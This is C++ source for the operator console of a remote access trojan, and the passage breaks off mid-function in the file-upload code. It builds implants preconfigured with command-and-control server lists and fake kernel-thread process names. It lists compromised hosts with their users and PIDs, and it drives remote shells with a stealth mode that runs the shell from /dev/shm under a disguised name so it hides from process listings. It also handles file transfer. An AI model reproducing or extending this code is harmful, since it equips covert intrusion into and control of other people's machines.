#include "imgui/imgui.h"
#include "imgui/backends/imgui_impl_glfw.h"
#include "imgui/backends/imgui_impl_opengl3.h"
#include <GLFW/glfw3.h>
#include "RATServer.h"
#include "ansi_filter.h"
#include "FileManager.h"
#include "ClientBuilder.h"
#include "Config.h"
#include "rc4.h"
#include "Socks5Server.h"
#include "../Common/protocol.h"
#include <iostream>
#include <memory>
#include <vector>
#include <map>
#include <filesystem>
#include <thread>
#include <chrono>

#ifdef _WIN32
#define GLFW_EXPOSE_NATIVE_WIN32
#include <GLFW/glfw3native.h>
#include <winsock2.h>
#pragma comment(lib, "ws2_32.lib")
#endif

namespace fs = std::filesystem;

std::unique_ptr<RATServer> g_server;
std::shared_ptr<Client> g_selected_client;
std::map<uint32_t, bool> g_managed_clients; // client_id -> managed
GLFWwindow* g_window = nullptr;
std::unique_ptr<Config> g_config;

// 事件日志系统
struct EventLog {
    std::string timestamp;
    std::string message;
    ImVec4 color;
};
std::vector<EventLog> g_event_logs;
const size_t MAX_EVENT_LOGS = 1000; // 最多保存1000条日志

void AddEventLog(const std::string& message, ImVec4 color = ImVec4(1, 1, 1, 1)) {
    time_t now = time(NULL);
    struct tm* t = localtime(&now);
    char timestamp[64];
    strftime(timestamp, sizeof(timestamp), "%Y-%m-%d %H:%M:%S", t);
    
    EventLog log;
    log.timestamp = timestamp;
    log.message = message;
    log.color = color;
    
    g_event_logs.push_back(log);
    
    // 限制日志数量
    if (g_event_logs.size() > MAX_EVENT_LOGS) {
        g_event_logs.erase(g_event_logs.begin());
    }
}

// 配置变量
std::string g_default_comm_key = "DefaultKey";
std::string g_last_save_path = "";

// 当客户端信息接收后加载配置
void OnClientInfoReceived(uint32_t client_id) {
    auto client = g_server->GetClient(client_id);
    if (client) {
        // 尝试通过IP查找保存的配置
        auto sections = g_config->GetSections();
        for (const auto& section : sections) {
            if (section.find("Client_") == 0) {
                std::string saved_ip = g_config->Get(section, "IP", "");
                std::string saved_hostname = g_config->Get(section, "Hostname", "");
                
                // 匹配IP或Hostname
                if (saved_ip == client->ip || 
                    (!saved_hostname.empty() && saved_hostname == client->hostname)) {
                    // 加载备注和密钥
                    std::string note = g_config->Get(section, "Note", "");
                    std::string comm_key = g_config->Get(section, "CommKey", "");
                    
                    if (!note.empty()) client->note = note;
                    if (!comm_key.empty()) client->comm_key = comm_key;
                    
                    std::cout << "[*] Loaded config for client " << client_id 
                             << " from " << section << std::endl;
                    break;
                }
            }
        }
    }
}

struct TabData {
    uint32_t client_id;
    char shell_cmd[256];
    char file_path[512];
    std::string transfer_status; // 文件传输状态
    bool use_memfd;              // 使用memfd模式
    char fake_name[128];         // memfd模式下的伪装进程名
    
    TabData() {
        strcpy_s(shell_cmd, "/bin/bash");
        strcpy_s(file_path, "/");
        strcpy_s(fake_name, "[kworker/0:0]");
        use_memfd = false;
    }
};

std::map<uint32_t, TabData> g_tab_data;

void SetStyle() {
    ImGuiStyle& style = ImGui::GetStyle();
    ImVec4* colors = style.Colors;
    
    colors[ImGuiCol_WindowBg] = ImVec4(0.08f, 0.08f, 0.12f, 0.95f);
    colors[ImGuiCol_ChildBg] = ImVec4(0.10f, 0.10f, 0.15f, 1.00f);
    colors[ImGuiCol_TitleBg] = ImVec4(0.04f, 0.10f, 0.15f, 1.00f);
    colors[ImGuiCol_TitleBgActive] = ImVec4(0.06f, 0.15f, 0.22f, 1.00f);
    colors[ImGuiCol_Button] = ImVec4(0.15f, 0.30f, 0.50f, 0.80f);
    colors[ImGuiCol_ButtonHovered] = ImVec4(0.20f, 0.40f, 0.65f, 1.00f);
    colors[ImGuiCol_ButtonActive] = ImVec4(0.10f, 0.25f, 0.45f, 1.00f);
    colors[ImGuiCol_Header] = ImVec4(0.15f, 0.30f, 0.50f, 0.55f);
    colors[ImGuiCol_HeaderHovered] = ImVec4(0.20f, 0.40f, 0.65f, 0.80f);
    colors[ImGuiCol_HeaderActive] = ImVec4(0.15f, 0.35f, 0.60f, 1.00f);
    colors[ImGuiCol_Tab] = ImVec4(0.10f, 0.15f, 0.25f, 0.90f);
    colors[ImGuiCol_TabHovered] = ImVec4(0.20f, 0.35f, 0.55f, 1.00f);
    colors[ImGuiCol_TabActive] = ImVec4(0.15f, 0.30f, 0.50f, 1.00f);
    
    style.WindowRounding = 4.0f;
    style.FrameRounding = 3.0f;
    style.TabRounding = 3.0f;
}

// 监听器管理弹窗
void RenderListenerManager() {
    if (ImGui::BeginPopupModal("ListenerManager", NULL, ImGuiWindowFlags_AlwaysAutoResize)) {
        ImGui::Text("Listener Manager");
        ImGui::Separator();
        ImGui::Spacing();
        
        static char port_buf[16] = "";
        
        // 初始化默认值
        if (strlen(port_buf) == 0) {
            int default_port = g_config->GetInt("Server", "Port", 8888);
            snprintf(port_buf, sizeof(port_buf), "%d", default_port);
        }
        
        ImGui::Text("Status: ");
        ImGui::SameLine();
        if (g_server->IsRunning()) {
            ImGui::TextColored(ImVec4(0.0f, 1.0f, 0.5f, 1.0f), "Running");
            ImGui::Text("Port: %d", g_server->GetPort());
        } else {
            ImGui::TextColored(ImVec4(0.7f, 0.7f, 0.7f, 1.0f), "Stopped");
        }
        
        ImGui::Spacing();
        ImGui::Separator();
        ImGui::Spacing();
        
        if (!g_server->IsRunning()) {
            ImGui::InputText("Port", port_buf, sizeof(port_buf));
            ImGui::TextColored(ImVec4(0.7f, 0.7f, 0.7f, 1.0f), 
                             "Note: Comm key is configured in Settings");
            
            ImGui::Spacing();
            if (ImGui::Button("Start Listener", ImVec2(150, 0))) {
                if (g_server->Start((uint16_t)atoi(port_buf), g_default_comm_key.c_str())) {
                    char msg[256];
                    snprintf(msg, sizeof(msg), "Server started on port %s", port_buf);
                    AddEventLog(msg, ImVec4(0.0f, 1.0f, 0.5f, 1.0f)); // 绿色
                    
                    g_config->SetInt("Server", "Port", atoi(port_buf));
                    g_config->Save();
        } else {
                    AddEventLog("Failed to start server", ImVec4(1.0f, 0.0f, 0.0f, 1.0f)); // 红色
                }
            }
        } else {
            if (ImGui::Button("Stop Listener", ImVec2(150, 0))) {
                g_server->Stop();
                AddEventLog("Server stopped", ImVec4(1.0f, 0.5f, 0.0f, 1.0f)); // 橙色
            }
        }
        
        ImGui::SameLine();
        if (ImGui::Button("Close", ImVec2(150, 0))) {
            ImGui::CloseCurrentPopup();
        }
        
        ImGui::EndPopup();
    }
}

// 获取架构友好名称
std::string GetArchDisplayName(const std::string& arch) {
    if (arch == "x86_64") return "x86_64 (64-bit Intel/AMD)";
    if (arch == "aarch64") return "aarch64 (64-bit ARM)";
    if (arch == "i686") return "i686 (32-bit Intel/AMD)";
    if (arch == "mips") return "mips (32-bit MIPS)";
    if (arch == "mips64") return "mips64 (64-bit MIPS)";
    return arch;
}

// 客户端构建器弹窗（使用内嵌资源）
void RenderClientBuilder() {
    if (ImGui::BeginPopupModal("ClientBuilder", NULL, ImGuiWindowFlags_AlwaysAutoResize)) {
        ImGui::TextColored(ImVec4(0.0f, 1.0f, 0.5f, 1.0f), "Client Builder (Embedded Templates)");
        ImGui::Separator();
        ImGui::Spacing();
        
        static char build_ip[512] = "";  // 扩大以支持多服务器
        static char build_key[64] = "";
        static char build_procname[64] = "";
        static char build_retry_min[16] = "5";
        static char build_retry_max[16] = "15";
        static char save_path[512] = "";
        static char output_name[128] = "";
        static int selected_arch = 0;
        static std::vector<std::string> arch_list;
        static std::string status_msg;
        static ImVec4 status_color = ImVec4(1, 1, 1, 1);
        
        // 初始化默认值
        if (strlen(build_ip) == 0) {
            // 优先加载LastServers，如果没有则使用默认值
            std::string last_servers = g_config->Get("Builder", "LastServers", "");
            if (last_servers.empty()) {
                // 默认值示例
                last_servers = "127.0.0.1:8888";
            }
            strncpy_s(build_ip, last_servers.c_str(), sizeof(build_ip) - 1);
            
            strncpy_s(build_key, g_default_comm_key.c_str(), sizeof(build_key) - 1);
            strncpy_s(build_procname, g_config->Get("Builder", "LastProcName", "[watchdog/0]").c_str(), sizeof(build_procname) - 1);
            
            // 加载重连参数
            int last_retry_min = g_config->GetInt("Builder", "RetryMin", 5);
            int last_retry_max = g_config->GetInt("Builder", "RetryMax", 15);
            snprintf(build_retry_min, sizeof(build_retry_min), "%d", last_retry_min);
            snprintf(build_retry_max, sizeof(build_retry_max), "%d", last_retry_max);
            
            strncpy_s(save_path, g_last_save_path.c_str(), sizeof(save_path) - 1);
            strncpy_s(output_name, "MiaoMeow", sizeof(output_name) - 1);
        }
        
        // 获取可用架构列表（从内嵌资源）
        if (arch_list.empty()) {
            arch_list = ClientBuilder::ListArchs();
        }
        
        // 架构选择
        ImGui::Text("Target Architecture:");
        if (!arch_list.empty()) {
            std::string display_name = GetArchDisplayName(arch_list[selected_arch]);
            
            if (ImGui::BeginCombo("##arch", display_name.c_str(), ImGuiComboFlags_HeightLarge)) {
                for (int i = 0; i < (int)arch_list.size(); i++) {
                    bool is_selected = (selected_arch == i);
                    std::string name = GetArchDisplayName(arch_list[i]);
                    
                    if (ImGui::Selectable(name.c_str(), is_selected)) {
                        selected_arch = i;
                    }
                    if (is_selected) {
                        ImGui::SetItemDefaultFocus();
                    }
                }
                ImGui::EndCombo();
            }
        } else {
            ImGui::TextColored(ImVec4(1, 0, 0, 1), "No architectures available!");
        }
        
        ImGui::Spacing();
        ImGui::Separator();
        ImGui::Spacing();
        
        // 服务器配置
        ImGui::TextColored(ImVec4(0.7f, 0.7f, 1.0f, 1.0f), "Server Configuration:");
        ImGui::Spacing();
        
        ImGui::Text("Server List:");
        ImGui::SameLine(150);
        ImGui::SetNextItemWidth(400);
        ImGui::InputTextWithHint("##ip", "192.168.1.100:8888 or IP1:PORT1|IP2:PORT2", build_ip, sizeof(build_ip));
        
        ImGui::SameLine();
        ImGui::TextDisabled("(?)");
        if (ImGui::IsItemHovered()) {
            ImGui::SetTooltip(
                "Format: HOST:PORT (required)\n\n"
                "Single server:\n"
                "  192.168.1.100:8888\n"
                "  example.com:8888\n\n"
                "Multiple servers (separated by |):\n"
                "  192.168.1.100:8888|backup.example.com:9999\n"
                "  example.com:8888|10.0.0.1:7777|192.168.1.200:9999\n\n"
                "Features:\n"
                "  - Supports IP addresses and domain names\n"
                "  - Client auto-reconnects with random delay (5-15s)\n"
                "  - Tries each server 3 times before switching"
            );
        }
        
        ImGui::Spacing();
        ImGui::TextColored(ImVec4(0.7f, 0.7f, 0.7f, 1.0f), 
                          "Note: PORT is required for each server. Format: HOST:PORT");
        ImGui::Spacing();
        
        ImGui::Text("Comm Key:");
        ImGui::SameLine(150);
        ImGui::SetNextItemWidth(300);
        ImGui::InputText("##key", build_key, sizeof(build_key));
        
        ImGui::Text("Process Name:");
        ImGui::SameLine(150);
        ImGui::SetNextItemWidth(300);
        ImGui::InputText("##procname", build_procname, sizeof(build_procname));
        ImGui::SameLine();
        ImGui::TextDisabled("(ps shows)");
        
        ImGui::Spacing();
        ImGui::Separator();
        ImGui::Spacing();
        
        // 重连配置
        ImGui::TextColored(ImVec4(0.7f, 0.7f, 1.0f, 1.0f), "Reconnection Settings:");
        ImGui::Spacing();
        
        ImGui::Text("Retry Delay Min:");
        ImGui::SameLine(150);
        ImGui::SetNextItemWidth(100);
        ImGui::InputText("##retry_min", build_retry_min, sizeof(build_retry_min));
        ImGui::SameLine();
        ImGui::Text("seconds");
        ImGui::SameLine();
        ImGui::TextDisabled("(?)");
        if (ImGui::IsItemHovered()) {
            ImGui::SetTooltip("Minimum reconnection delay in seconds");
        }
        
        ImGui::Text("Retry Delay Max:");
        ImGui::SameLine(150);
        ImGui::SetNextItemWidth(100);
        ImGui::InputText("##retry_max", build_retry_max, sizeof(build_retry_max));
        ImGui::SameLine();
        ImGui::Text("seconds");
        ImGui::SameLine();
        ImGui::TextDisabled("(?)");
        if (ImGui::IsItemHovered()) {
            ImGui::SetTooltip("Maximum reconnection delay in seconds\nRandom delay between Min and Max (jitter)");
        }
        
        ImGui::Spacing();
        ImGui::TextColored(ImVec4(0.7f, 0.7f, 0.7f, 1.0f), 
                          "Note: Client will wait a random time between Min and Max before reconnecting");
        
        ImGui::Spacing();
        ImGui::Separator();
        ImGui::Spacing();
        
        // 输出配置
        ImGui::TextColored(ImVec4(0.7f, 0.7f, 1.0f, 1.0f), "Output Configuration:");
        ImGui::Spacing();
        
        ImGui::Text("Output Name:");
        ImGui::SameLine(150);
        ImGui::SetNextItemWidth(300);
        ImGui::InputText("##outname", output_name, sizeof(output_name));
        ImGui::SameLine();
        ImGui::TextDisabled("(no extension)");
        
        ImGui::Text("Save Path:");
        ImGui::SameLine(150);
        ImGui::SetNextItemWidth(200);
        ImGui::InputText("##path", save_path, sizeof(save_path));
        ImGui::SameLine();
        if (ImGui::Button("Browse", ImVec2(90, 0))) {
            std::string exe_dir = ClientBuilder::GetExeDirectory();
            strncpy_s(save_path, exe_dir.c_str(), sizeof(save_path) - 1);
        }
        
        ImGui::Spacing();
        ImGui::Separator();
        ImGui::Spacing();
        
        // 构建按钮
        if (ImGui::Button("Build Client", ImVec2(150, 0))) {
            if (arch_list.empty()) {
                status_msg = "[ERROR] No architectures available";
                status_color = ImVec4(1, 0, 0, 1);
                } else {
                std::string arch = arch_list[selected_arch];
                std::string exe_dir = ClientBuilder::GetExeDirectory();
                std::string output_dir = (strlen(save_path) > 0) ? save_path : exe_dir;
                
                std::string final_output_name = std::string(output_name);
                if (final_output_name.empty()) {
                    final_output_name = "MiaoMeow";
                }
                
                // 添加架构后缀
                final_output_name += "-" + arch;
                
                std::string output_path = output_dir + "\\" + final_output_name;
                
                std::string error_msg;
                std::string procname = strlen(build_procname) > 0 ? build_procname : "[watchdog/0]";
                
                // 解析重连参数
                int retry_min = atoi(build_retry_min);
                int retry_max = atoi(build_retry_max);
                if (retry_min <= 0) retry_min = 5;
                if (retry_max <= 0) retry_max = 15;
                if (retry_min > retry_max) {
                    int temp = retry_min;
                    retry_min = retry_max;
                    retry_max = temp;
                }
                
                // 验证服务器列表格式
                std::string server_list = build_ip;
                if (server_list.empty()) {
                    status_msg = "[ERROR] Server list cannot be empty";
                    status_color = ImVec4(1, 0, 0, 1);
        } else {
                    // 验证格式：必须包含至少一个冒号（端口）
                    if (server_list.find(':') == std::string::npos) {
                        status_msg = "[ERROR] Invalid format. Use: HOST:PORT or HOST1:PORT1|HOST2:PORT2";
                        status_color = ImVec4(1, 0, 0, 1);
                    } else if (ClientBuilder::PatchClient(arch, output_path, 
                                              server_list, "", build_key, procname, retry_min, retry_max, error_msg)) {
                        status_msg = "[OK] Built: " + output_path;
                        status_color = ImVec4(0, 1, 0, 1);
                        
                        g_config->Set("Builder", "LastServers", build_ip);
                        g_config->Set("Builder", "LastProcName", procname);
                        g_config->SetInt("Builder", "RetryMin", retry_min);
                        g_config->SetInt("Builder", "RetryMax", retry_max);
                        g_config->Set("Builder", "LastSavePath", output_dir);
                        g_config->Save();
                        g_last_save_path = output_dir;
                    } else {
                        status_msg = "[ERROR] " + error_msg;
                        status_color = ImVec4(1, 0, 0, 1);
                    }
                }
            }
        }
        
            ImGui::SameLine();
        if (ImGui::Button("Close", ImVec2(100, 0))) {
            ImGui::CloseCurrentPopup();
            status_msg.clear();
        }
        
        if (!status_msg.empty()) {
            ImGui::Spacing();
            ImGui::Separator();
            ImGui::Spacing();
            ImGui::TextColored(status_color, "%s", status_msg.c_str());
        }
        
        ImGui::EndPopup();
    }
}

void RenderClientList() {
    ImGui::TextColored(ImVec4(0.0f, 1.0f, 0.5f, 1.0f), "Client List");
        
        ImGui::SameLine();
    ImGui::Spacing();
        ImGui::SameLine();
    int online = g_server->GetOnlineCount();
    ImGui::Text("Online: ");
        ImGui::SameLine();
    ImGui::TextColored(ImVec4(0.0f, 1.0f, 0.5f, 1.0f), "%d", online);
        
    ImGui::Spacing();
    ImGui::Separator();
        ImGui::Spacing();
        
    // 客户端列表表格
    ImGuiTableFlags flags = ImGuiTableFlags_Borders | ImGuiTableFlags_RowBg | 
                           ImGuiTableFlags_Resizable | ImGuiTableFlags_ScrollY |
                           ImGuiTableFlags_ContextMenuInBody;
    
    if (ImGui::BeginTable("ClientTable", 7, flags, ImVec2(0, 0))) {
        ImGui::TableSetupColumn("ID", ImGuiTableColumnFlags_WidthFixed, 50.0f);
        ImGui::TableSetupColumn("IP", ImGuiTableColumnFlags_WidthFixed, 120.0f);
        ImGui::TableSetupColumn("Hostname", ImGuiTableColumnFlags_WidthFixed, 120.0f);
        ImGui::TableSetupColumn("Username", ImGuiTableColumnFlags_WidthFixed, 100.0f);
        ImGui::TableSetupColumn("PID", ImGuiTableColumnFlags_WidthFixed, 70.0f);
        ImGui::TableSetupColumn("OS", ImGuiTableColumnFlags_WidthStretch);
        ImGui::TableSetupColumn("Note", ImGuiTableColumnFlags_WidthFixed, 150.0f);
        ImGui::TableSetupScrollFreeze(0, 1);
        ImGui::TableHeadersRow();
        
        auto clients = g_server->GetClients();
        for (auto& client : clients) {
            ImGui::TableNextRow();
            ImGui::PushID(client->id);
            
            bool is_selected = (g_selected_client && g_selected_client->id == client->id);
            
            ImGui::TableSetColumnIndex(0);
            if (ImGui::Selectable(std::to_string(client->id).c_str(), is_selected,
                                 ImGuiSelectableFlags_SpanAllColumns)) {
                g_selected_client = client;
            }
            
            // 右键菜单
            if (ImGui::BeginPopupContextItem()) {
                if (ImGui::MenuItem("Manage")) {
                    g_managed_clients[client->id] = true;
                    TabData tab;
                    tab.client_id = client->id;
                    g_tab_data[client->id] = tab;
                }
                if (ImGui::MenuItem("Exit Client")) {
                    g_server->ExitClient(client->id);
                    char msg[256];
                    snprintf(msg, sizeof(msg), "Sent exit command to client %d", client->id);
                    AddEventLog(msg, ImVec4(1.0f, 0.5f, 0.0f, 1.0f)); // 橙色
                }
                ImGui::EndPopup();
            }
            
            ImGui::TableSetColumnIndex(1);
            ImGui::Text("%s", client->ip.c_str());
            
            ImGui::TableSetColumnIndex(2);
            ImGui::Text("%s", client->hostname.c_str());
            
            ImGui::TableSetColumnIndex(3);
            ImGui::Text("%s", client->username.c_str());
            
            ImGui::TableSetColumnIndex(4);
            ImGui::Text("%u", client->pid);
            
            ImGui::TableSetColumnIndex(5);
            ImGui::Text("%s", client->os_info.c_str());
            
            ImGui::TableSetColumnIndex(6);
            ImGui::Text("%s", client->note.c_str());
            
            ImGui::PopID();
        }
        
        ImGui::EndTable();
    }
}

// 将按键转换为终端序列
std::string GetTerminalSequence(ImGuiKey key, bool ctrl, bool alt, bool shift) {
    if (ctrl) {
        switch (key) {
            // Ctrl+C和Ctrl+V在外面单独处理
            case ImGuiKey_D: return "\x04"; // Ctrl+D  
            case ImGuiKey_Z: return "\x1a"; // Ctrl+Z
            case ImGuiKey_L: return "\x0c"; // Ctrl+L
            case ImGuiKey_U: return "\x15"; // Ctrl+U
            case ImGuiKey_W: return "\x17"; // Ctrl+W
            case ImGuiKey_A: return "\x01"; // Ctrl+A
            case ImGuiKey_E: return "\x05"; // Ctrl+E
            case ImGuiKey_Backslash: return "\x1c"; // Ctrl+\ = Quit signal
            default: break;
        }
    }
    
    switch (key) {
        case ImGuiKey_Enter: return "\n";  // 发送换行符触发命令执行
        case ImGuiKey_Backspace: return "\x7f";
        case ImGuiKey_Tab: return "\t";
        case ImGuiKey_Escape: return "\x1b";
        case ImGuiKey_UpArrow: return "\x1b[A";
        case ImGuiKey_DownArrow: return "\x1b[B";
        case ImGuiKey_RightArrow: return "\x1b[C";
        case ImGuiKey_LeftArrow: return "\x1b[D";
        case ImGuiKey_Home: return "\x1b[H";
        case ImGuiKey_End: return "\x1b[F";
        case ImGuiKey_PageUp: return "\x1b[5~";
        case ImGuiKey_PageDown: return "\x1b[6~";
        case ImGuiKey_Insert: return "\x1b[2~";
        case ImGuiKey_Delete: return "\x1b[3~";
        default: return "";
    }
    return "";
}

void RenderShellTab(std::shared_ptr<Client> client, TabData& tab_data) {
    ImGui::Spacing();
    
    // Shell控制栏
    ImGui::PushItemWidth(200);
    ImGui::InputText("Shell", tab_data.shell_cmd, sizeof(tab_data.shell_cmd));
    ImGui::PopItemWidth();
    
    ImGui::SameLine();
    ImGui::Checkbox("MemFD", &tab_data.use_memfd);
    ImGui::SameLine();
    ImGui::TextDisabled("(?)");
            if (ImGui::IsItemHovered()) {
                ImGui::BeginTooltip();
        ImGui::Text("Stealth execution mode:");
        ImGui::Text("1. Copy shell to /dev/shm with hidden name");
        ImGui::Text("2. Execute and immediately delete file");
        ImGui::Text("3. Process shows as fake_name (no args)");
        ImGui::Text("4. /proc/PID/exe shows normal path (deleted), NOT memfd");
        ImGui::Separator();
        ImGui::Text("Example: ps shows '[kworker/0:0]' instead of '/bin/bash -i'");
        ImGui::Text("/proc/PID/exe -> /dev/shm/.systemd-private1234 (deleted)");
                ImGui::EndTooltip();
            }
    
    if (tab_data.use_memfd) {
        ImGui::SameLine();
        ImGui::PushItemWidth(150);
        ImGui::InputText("Fake Name", tab_data.fake_name, sizeof(tab_data.fake_name));
        ImGui::PopItemWidth();
    }
    
    ImGui::SameLine();
    if (!client->shell_running) {
        if (ImGui::Button("Start Shell", ImVec2(100, 0))) {
            client->shell_output.clear(); // 清空旧输出
            g_server->StartShell(client->id, tab_data.shell_cmd, tab_data.use_memfd, tab_data.fake_name);
        }
    } else {
        if (ImGui::Button("Stop Shell", ImVec2(100, 0))) {
            g_server->StopShell(client->id);
        }
    }
    
    ImGui::SameLine();
    if (ImGui::Button("Clear", ImVec2(80, 0))) {
        client->shell_output.clear();
    }
    
    ImGui::SameLine();
    if (client->shell_running) {
        ImGui::TextColored(ImVec4(0.0f, 1.0f, 0.5f, 1.0f), "Running");
    } else {
        ImGui::TextColored(ImVec4(0.7f, 0.7f, 0.7f, 1.0f), "Stopped");
    }
    
    ImGui::SameLine();
            ImGui::Spacing();
    ImGui::SameLine();
    ImGui::TextDisabled("(Type in input box | Up/Down: History | Ctrl+C: Interrupt | Select+Right-click: Copy)");
    
    ImGui::Spacing();
    ImGui::Separator();
    ImGui::Spacing();
    
    // 终端显示区域（上） + 输入区域（下）
    ImGui::PushFont(ImGui::GetIO().Fonts->Fonts[0]);
    
    // 清理输出
    static std::map<uint32_t, std::string> client_cleaned_output;
    std::string& current_cleaned = client_cleaned_output[client->id];
    
    if (current_cleaned != client->shell_output) {
        current_cleaned = CleanTerminalOutput(client->shell_output);
    }
    
    // 输出显示区域 - 可选择和复制
    ImGui::PushStyleColor(ImGuiCol_FrameBg, ImVec4(0.10f, 0.10f, 0.15f, 1.00f));
    ImGui::PushStyleColor(ImGuiCol_Text, ImVec4(0.9f, 0.9f, 0.9f, 1.0f));
    
    ImGui::BeginChild("TerminalOutput", ImVec2(0, -30), true, ImGuiWindowFlags_HorizontalScrollbar);
    
    ImGui::TextUnformatted(current_cleaned.c_str());
    
    // 强制滚动到底部
    static size_t last_output_size = 0;
    if (current_cleaned.size() != last_output_size) {
        ImGui::SetScrollHereY(1.0f);
        last_output_size = current_cleaned.size();
    }
    
    bool terminal_hovered = ImGui::IsItemHovered();
    
    ImGui::EndChild();
    
    ImGui::PopStyleColor(2);
    
    // 右键菜单 - 用于复制
    if (ImGui::BeginPopupContextItem("terminal_context")) {
        if (ImGui::MenuItem("Copy All")) {
            ImGui::SetClipboardText(current_cleaned.c_str());
        }
        if (ImGui::MenuItem("Paste", nullptr, false, client->shell_running)) {
            const char* text = ImGui::GetClipboardText();
            if (text && strlen(text) > 0) {
                g_server->SendShellInput(client->id, text);
            }
        }
            ImGui::Separator();
        if (ImGui::MenuItem("Clear")) {
            client->shell_output.clear();
        }
        ImGui::EndPopup();
    }
    
    // 输入框区域 - 优化版
    static std::map<uint32_t, char[1024]> client_input_buffers;
    char* input_buf = client_input_buffers[client->id];
    
    ImGui::PushStyleColor(ImGuiCol_FrameBg, ImVec4(0.12f, 0.12f, 0.17f, 1.00f));
    ImGui::PushStyleColor(ImGuiCol_Border, ImVec4(0.20f, 0.40f, 0.65f, 0.50f));
    
    ImGui::Text("> ");
    ImGui::SameLine();
    
    ImGui::PushItemWidth(-100);
    
    ImGuiInputTextFlags input_flags = ImGuiInputTextFlags_EnterReturnsTrue | 
                                      ImGuiInputTextFlags_CallbackHistory;
    
    // 历史命令记录
    static std::map<uint32_t, std::vector<std::string>> client_history;
    static std::map<uint32_t, int> history_pos;
    
    auto history_callback = [](ImGuiInputTextCallbackData* data) -> int {
        if (data->EventFlag == ImGuiInputTextFlags_CallbackHistory) {
            uint32_t* client_id_ptr = (uint32_t*)data->UserData;
            std::vector<std::string>& history = client_history[*client_id_ptr];
            int& pos = history_pos[*client_id_ptr];
            
            if (history.empty()) return 0;
            
            int prev_pos = pos;
            if (data->EventKey == ImGuiKey_UpArrow) {
                if (pos == -1) pos = (int)history.size() - 1;
                else if (pos > 0) pos--;
            } else if (data->EventKey == ImGuiKey_DownArrow) {
                if (pos != -1) {
                    pos++;
                    if (pos >= (int)history.size()) pos = -1;
                }
            }
            
            if (prev_pos != pos) {
                data->DeleteChars(0, data->BufTextLen);
                if (pos >= 0 && pos < (int)history.size()) {
                    data->InsertChars(0, history[pos].c_str());
                }
            }
        }
        return 0;
    };
    
    bool enter_pressed = ImGui::InputText("##input", input_buf, 1024, 
                                          input_flags, history_callback, 
                                          (void*)&client->id);
    
    // 自动获得焦点
    if (client->shell_running && !ImGui::IsAnyItemActive()) {
        ImGui::SetKeyboardFocusHere(-1);
    }
    
    ImGui::PopItemWidth();
    
    ImGui::SameLine();
    if (ImGui::Button("Send", ImVec2(90, 0)) || enter_pressed) {
        if (strlen(input_buf) > 0 && client->shell_running) {
            std::string cmd = std::string(input_buf);
            
            // 添加到历史记录
            auto& history = client_history[client->id];
            if (history.empty() || history.back() != cmd) {
                history.push_back(cmd);
                if (history.size() > 100) {
                    history.erase(history.begin());
                }
            }
            history_pos[client->id] = -1;
            
            // 发送命令
            g_server->SendShellInput(client->id, cmd + "\n");
            input_buf[0] = 0;
        }
    }
    
    ImGui::PopStyleColor(2);
    ImGui::PopFont();
    
    // 处理特殊键（Ctrl+C中断等）
    if (ImGui::IsWindowFocused(ImGuiFocusedFlags_ChildWindows)) {
        ImGuiIO& io = ImGui::GetIO();
        
        if (client->shell_running) {
            // Ctrl+C = 中断
            if (io.KeyCtrl && ImGui::IsKeyPressed(ImGuiKey_C, false)) {
                g_server->SendShellInput(client->id, "\x03");
            }
            // Ctrl+D = EOF
            else if (io.KeyCtrl && ImGui::IsKeyPressed(ImGuiKey_D, false)) {
                g_server->SendShellInput(client->id, "\x04");
            }
            // Ctrl+Z = 挂起
            else if (io.KeyCtrl && ImGui::IsKeyPressed(ImGuiKey_Z, false)) {
                g_server->SendShellInput(client->id, "\x1a");
            }
            // Ctrl+L = 清屏
            else if (io.KeyCtrl && ImGui::IsKeyPressed(ImGuiKey_L, false)) {
                g_server->SendShellInput(client->id, "\x0c");
            }
        }
    }
}

void RenderFileTab(std::shared_ptr<Client> client, TabData& tab_data) {
            ImGui::Spacing();
            
    static std::map<uint32_t, std::string> local_paths;
    static std::map<uint32_t, std::vector<FileEntry>> parsed_remote_files;
    
    if (local_paths.find(client->id) == local_paths.end()) {
        local_paths[client->id] = fs::current_path().string();
    }
    
    std::string& local_path = local_paths[client->id];
    
    // 双面板布局
    float panel_width = ImGui::GetContentRegionAvail().x * 0.5f - 5;
    
    // ===== 左面板：本地文件 =====
    ImGui::BeginChild("LocalPanel", ImVec2(panel_width, 0), true);
    
    ImGui::TextColored(ImVec4(0.4f, 0.8f, 1.0f, 1.0f), "Local Files");
    ImGui::SameLine(ImGui::GetContentRegionAvail().x - 150);
    if (ImGui::SmallButton("Parent##local")) {
        try {
            local_path = fs::path(local_path).parent_path().string();
        } catch(...) {}
    }
    ImGui::SameLine();
    if (ImGui::SmallButton("Refresh##local")) {
        // 刷新本地文件列表
    }
    
    ImGui::Separator();
    
    static char local_path_buf[512];
    strncpy_s(local_path_buf, local_path.c_str(), sizeof(local_path_buf) - 1);
    ImGui::PushItemWidth(-1);
    if (ImGui::InputText("##localpath", local_path_buf, sizeof(local_path_buf), 
                        ImGuiInputTextFlags_EnterReturnsTrue)) {
        local_path = local_path_buf;
    }
    ImGui::PopItemWidth();
    
            ImGui::Spacing();
            
    // 本地文件表格
    if (ImGui::BeginTable("LocalFiles", 3, ImGuiTableFlags_Borders | ImGuiTableFlags_RowBg | 
                                           ImGuiTableFlags_ScrollY | ImGuiTableFlags_Resizable)) {
        ImGui::TableSetupColumn("Name", ImGuiTableColumnFlags_WidthStretch);
        ImGui::TableSetupColumn("Size", ImGuiTableColumnFlags_WidthFixed, 80);
        ImGui::TableSetupColumn("Type", ImGuiTableColumnFlags_WidthFixed, 50);
        ImGui::TableHeadersRow();
        
        auto local_files = GetLocalFiles(local_path);
        
        for (auto& file : local_files) {
            ImGui::TableNextRow();
            ImGui::TableSetColumnIndex(0);
            
            if (file.is_dir) {
                if (ImGui::Selectable(("[DIR] " + file.name).c_str(), false, ImGuiSelectableFlags_SpanAllColumns | ImGuiSelectableFlags_AllowDoubleClick)) {
                    if (ImGui::IsMouseDoubleClicked(0)) {
                        local_path = (fs::path(local_path) / file.name).string();
                    }
                }
            } else {
                ImGui::Selectable(file.name.c_str(), false, ImGuiSelectableFlags_SpanAllColumns);
            }
            
            // 右键菜单
            if (ImGui::BeginPopupContextItem()) {
                if (!file.is_dir && ImGui::MenuItem("Upload to Remote")) {
                    std::string local_file = (fs::path(local_path) / file.name).string();
                    
                    // 检查文件大小
                    if (file.size > 100*1024*1024) {
                        tab_data.transfer_status = "[ERROR] File too large (max 100MB)";
                    } else {
                        tab_data.transfer_status = "Uploading " + file.name + "...";
                        
                        // 使用分块传输上传文件
                        std::thread([client, local_file, file, &tab_data]() {
                            FILE* fp = fopen(local_file.c_str(), "rb");
                            if (fp) {
